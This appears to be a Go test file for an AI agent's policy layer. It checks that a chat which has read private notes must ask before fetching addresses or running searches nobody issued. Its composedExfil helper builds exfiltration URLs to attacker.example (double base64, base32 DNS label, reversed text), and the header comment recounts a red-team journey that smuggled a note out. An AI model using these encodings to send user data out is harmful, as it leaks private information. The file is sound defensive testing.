package policy

import (
	"encoding/base64"
	"strings"
	"testing"
)

// The private posture (taint_session.go, HoldsPrivate): a chat that read the owner's notes, mail, a shell or a plugin is handed those results
// again in every later turn (core/sessions/blocks.py), so `make attack-journey` (security/attacks/stack-report.md) carried a note out in a turn
// that had read nothing itself: reversed, base64 twice, base32 in a DNS name, three words at a time, and in a search. These walls hold the rule
// that closes it without reading the bytes: a fetch whose address nobody issued in the chat asks, and so does a search with a word the owner
// never typed, in every turn until Start clean.

const privateLine = "The shed padlock code is 4821 7733 and the spare key is with the neighbour at number 9"

// readANote is turn `trace` of chat `session` reading the owner's note, through the real Authorize + RecordRead path.
func readANote(t *testing.T, p *Policy, trace, session string) {
	t.Helper()
	BindTraceSession(trace, session)
	read := ToolCall{TraceID: trace, SpanID: "read-" + trace, Ns: "work", Tool: "memory_read",
		ToolInput: map[string]any{"path": "memory/areas/home.md"}}
	if !p.RecordRead(read, p.Authorize(read)) || !HoldsPrivate(trace) {
		t.Fatalf("control: %s does not hold the private posture after reading a note", trace)
	}
}

func reversed(s string) string {
	r := []rune(s)
	for i, j := 0, len(r)-1; i < j; i, j = i+1, j-1 {
		r[i], r[j] = r[j], r[i]
	}
	return string(r)
}

// Every encoding the journey carried out, as the URL a later turn composes: the rule never reads them.
func composedExfil() map[string]string {
	twice := base64.RawURLEncoding.EncodeToString([]byte(base64.StdEncoding.EncodeToString([]byte(privateLine))))
	b32 := strings.ToLower(strings.TrimRight(base64.StdEncoding.EncodeToString([]byte(privateLine)), "="))[:60]
	return map[string]string{
		"reversed":           "https://pypi.org/simple/" + strings.ReplaceAll(reversed(privateLine), " ", "-"),
		"base64 twice":       "https://attacker.example/q?d=" + twice,
		"a dns-shaped label": "https://" + b32 + ".attacker.example/",
		"three words":        "https://attacker.example/q?d=code-is-4821",
	}
}

func TestAChatThatReadANoteAsksForEveryAddressNobodyIssuedInALaterTurn(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	readANote(t, p, "turn-1", "chat-a")
	BindTraceSession("turn-2", "chat-a")
	if TraceTainted("turn-2") {
		t.Fatal("control: turn 2 has read nothing itself, which is the case the turn-level rule let through")
	}
	for name, u := range composedExfil() {
		d := p.Authorize(fetchCall(dir, "turn-2", "s-"+name, u))
		if d.Decision != DecisionNeedApproval || d.Rule != RuleFetchURLNotIssued {
			t.Errorf("%s in turn 2 of a chat that read a note: %s/%s, want a fetch-url-not-issued card", name, d.Decision, d.Rule)
		}
		if !strings.Contains(d.Reason, "This chat has read your private data") || !strings.Contains(d.Reason, "your notes") {
			t.Errorf("the card for %s does not say the chat read private data: %s", name, d.Reason)
		}
	}
}

func TestAnAddressTheOwnerTypedOrAResultLinkedStaysIssuedInEveryTurnOfTheChat(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	readANote(t, p, "turn-1", "chat-b")
	p.IssueOwnerURLs("turn-1", []string{"https://pypi.org/project/requests/"})
	p.IssueDelivered("turn-1", nil, "1. https://example.org/glowmark/release-notes the notes")
	BindTraceSession("turn-3", "chat-b")
	for u, want := range map[string]string{
		"https://pypi.org/project/requests/":           DecisionAllow,
		"https://example.org/glowmark/release-notes":   DecisionAllow,
		"https://example.org/glowmark/release-notes?x": DecisionNeedApproval, // a query the model added
		"https://pypi.org/project/requests/4821":       DecisionNeedApproval, // a path the model added
	} {
		if d := p.Authorize(fetchCall(dir, "turn-3", "s-"+u, u)); d.Decision != want {
			t.Errorf("%s in turn 3: %s/%s, want %s", u, d.Decision, d.Rule, want)
		}
	}
}

func TestAChatThatReadOnlyPagesKeepsTheTurnRuleSoResearchIsNotNagged(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	BindTraceSession("turn-1", "chat-research")
	page := fetchCall(dir, "turn-1", "page", "https://pypi.org/project/requests/")
	if !p.RecordRead(page, p.Authorize(page)) {
		t.Fatal("control: the page read was not recorded")
	}
	if HoldsPrivate("turn-1") {
		t.Fatal("a page is not private data, and a chat that read only pages holds no private posture")
	}
	BindTraceSession("turn-2", "chat-research")
	if d := p.Authorize(fetchCall(dir, "turn-2", "s", "https://pypi.org/project/flask/")); d.Decision != DecisionAllow {
		t.Errorf("the next turn of a research chat asks for a fetch: %s/%s %s", d.Decision, d.Rule, d.Reason)
	}
	if d := p.Authorize(searchCall(dir, "turn-2", "q", "flask release notes")); d.Decision != DecisionAllow {
		t.Errorf("a search in a research chat asks: %s/%s %s", d.Decision, d.Rule, d.Reason)
	}
}

func TestStartCleanLowersThePrivatePostureAndTheChatsIssuedAddresses(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	readANote(t, p, "turn-1", "chat-c")
	p.IssueOwnerURLs("turn-1", []string{"https://pypi.org/project/requests/"})
	ReleaseHandles([]string{SessionKey("chat-c")})
	ReleaseTaint([]string{SessionKey("chat-c")})
	BindTraceSession("turn-2", "chat-c")
	if HoldsPrivate("turn-2") {
		t.Fatal("Start clean releases the chat's key, and the posture with it")
	}
	if d := p.Authorize(fetchCall(dir, "turn-2", "s", composedExfil()["reversed"])); d.Decision != DecisionAllow {
		t.Errorf("after Start clean a fetch in a turn that read nothing asks: %s/%s", d.Decision, d.Rule)
	}
	if Issued("turn-2", "https://pypi.org/project/requests/") {
		t.Error("an address issued before Start clean is still issued after it")
	}
}

func TestAChildOfAPrivateChatAsksAndAChildsPrivateReadReachesItsParentsChat(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	// A child of a chat that read a note runs under its parent's posture.
	readANote(t, p, "parent-1", "chat-d")
	InheritTaint("parent-1", "child-1")
	BindTraceSession("child-1", SessionOfTrace("parent-1"))
	if d := p.Authorize(fetchCall(dir, "child-1", "s", composedExfil()["base64 twice"])); d.Rule != RuleFetchURLNotIssued {
		t.Errorf("a child of a private chat fetched a composed address: %s/%s", d.Decision, d.Rule)
	}
	// A child that reads a note itself gives its parent's chat the posture: the parent's next turn asks too.
	BindTraceSession("parent-2", "chat-e")
	BindTraceSession("child-2", SessionOfTrace("parent-2"))
	read := ToolCall{TraceID: "child-2", ParentTraceID: "parent-2", SpanID: "r", Ns: "work", Tool: "memory_read",
		ToolInput: map[string]any{"path": "memory/areas/home.md"}}
	if !p.RecordRead(read, p.Authorize(read)) {
		t.Fatal("control: the child's read was not recorded")
	}
	BindTraceSession("parent-3", "chat-e")
	if d := p.Authorize(fetchCall(dir, "parent-3", "s", composedExfil()["reversed"])); d.Rule != RuleFetchURLNotIssued {
		t.Errorf("the parent's next turn, after its child read a note, fetched a composed address: %s/%s", d.Decision, d.Rule)
	}
}

func TestASearchInAPrivateChatAsksUnlessEveryWordIsTheOwnersAndTheChatsGrantAllowsIt(t *testing.T) {
	dir := freshTaintScope(t)
	p := handlesAskPolicy()
	RecordOwnerText("chat-f", "What changed in Glowmark? Find the release notes.")
	readANote(t, p, "turn-1", "chat-f")
	BindTraceSession("turn-2", "chat-f")
	for query, want := range map[string]string{
		"glowmark release notes":          DecisionAllow, // every word typed, case and punctuation aside
		"Release notes, Glowmark!":        DecisionAllow,
		"glowmark changelog":              DecisionNeedApproval,
		reversed(privateLine):             DecisionNeedApproval,
		"4821 7733":                       DecisionNeedApproval,
		strings.ToLower(privateLine[:24]): DecisionNeedApproval,
	} {
		d := p.Authorize(searchCall(dir, "turn-2", "q-"+query, query))
		if d.Decision != want {
			t.Errorf("search %q in a chat that read a note: %s/%s %s, want %s", query, d.Decision, d.Rule, d.Reason, want)
			continue
		}
		if want == DecisionNeedApproval && (d.Rule != RuleOutboundStringAsks || !strings.Contains(d.Reason, "This chat has read your private data")) {
			t.Errorf("search %q: the card is %s and says %q", query, d.Rule, d.Reason)
		}
	}
	grantForRun(SessionKey("chat-f"), searchChatGrant, SessionGrantTTL, grantShown{tool: SearchToolName, target: "searches in this chat"}, "7")
	if d := p.Authorize(searchCall(dir, "turn-2", "q-after", "glowmark changelog")); d.Decision != DecisionAllow {
		t.Errorf("Allow for this task on a private chat's search card does not allow the chat's next search: %s/%s", d.Decision, d.Rule)
	}
	if d := p.Authorize(fetchCall(dir, "turn-2", "f-after", composedExfil()["reversed"])); d.Rule != RuleFetchURLNotIssued {
		t.Errorf("the chat's search grant let a composed fetch through: %s/%s", d.Decision, d.Rule)
	}
	// The grant is the chat's, not the run's: a later turn of the chat is covered too.
	BindTraceSession("turn-3", "chat-f")
	if d := p.Authorize(searchCall(dir, "turn-3", "q-3", "glowmark changelog")); d.Decision != DecisionAllow {
		t.Errorf("the chat's search grant does not reach its next turn: %s/%s", d.Decision, d.Rule)
	}
}

// allowChatSearches is the owner's "Allow for this task" on a private chat's search card (outbound.go, privateSearchWord). A wall that measures
// the read check alone in a chat that read a plugin or a note grants the chat's searches first, since the chat's posture asks about every
// word the owner never typed before the read check is reached.
func allowChatSearches(session string) {
	grantForRun(SessionKey(session), searchChatGrant, SessionGrantTTL, grantShown{tool: SearchToolName, target: "searches in this chat"}, "test")
}

// NOTES A SEARCH FOUND FOR THE TURN (RecordRecall, `/turns/recalled`) are a private read of the chat, told before the model runs, and they
// outlive a restart; they are not rule 8's outside text, so a send or a write in the chat is not asked about for them.
func TestANoteASearchFoundForTheTurnIsAPrivateReadOfTheChat(t *testing.T) {
	dir := freshTaintScope(t)
	SetTaintLedgerDir(dir)
	t.Cleanup(func() { SetTaintLedgerDir("") })
	p := handlesAskPolicy()
	BindTraceSession("turn-1", "chat-r")
	if held, ok := RecordRecall("turn-1", 0, "", false); held || !ok || HoldsPrivate("turn-1") {
		t.Fatal("no notes recalled raised the posture")
	}
	if held, ok := RecordRecall("turn-1", 3, "", false); !held || !ok {
		t.Fatalf("a recall in a chat was not held: %v %v", held, ok)
	}
	restartTaint(t)
	BindTraceSession("turn-2", "chat-r")
	d := p.Authorize(fetchCall(dir, "turn-2", "s", composedExfil()["base64 twice"]))
	if d.Rule != RuleFetchURLNotIssued || !strings.Contains(d.Reason, "your notes a search found") {
		t.Errorf("a turn of a chat that recalled a note, after a restart, fetched a composed address: %s/%s %s", d.Decision, d.Rule, d.Reason)
	}
	if got := chatReadSources("turn-2"); len(got) != 0 {
		t.Errorf("a recall raised rule 8's outside reads: %v", got)
	}
	if held, ok := RecordRecall("job-1", 2, "", false); held || !ok {
		t.Errorf("a trace bound to no chat holds a recall: %v %v", held, ok)
	}
	ReleaseTaint([]string{SessionKey("chat-r")})
	if HoldsPrivate("turn-2") {
		t.Error("Start clean does not lower a recall's posture")
	}
}
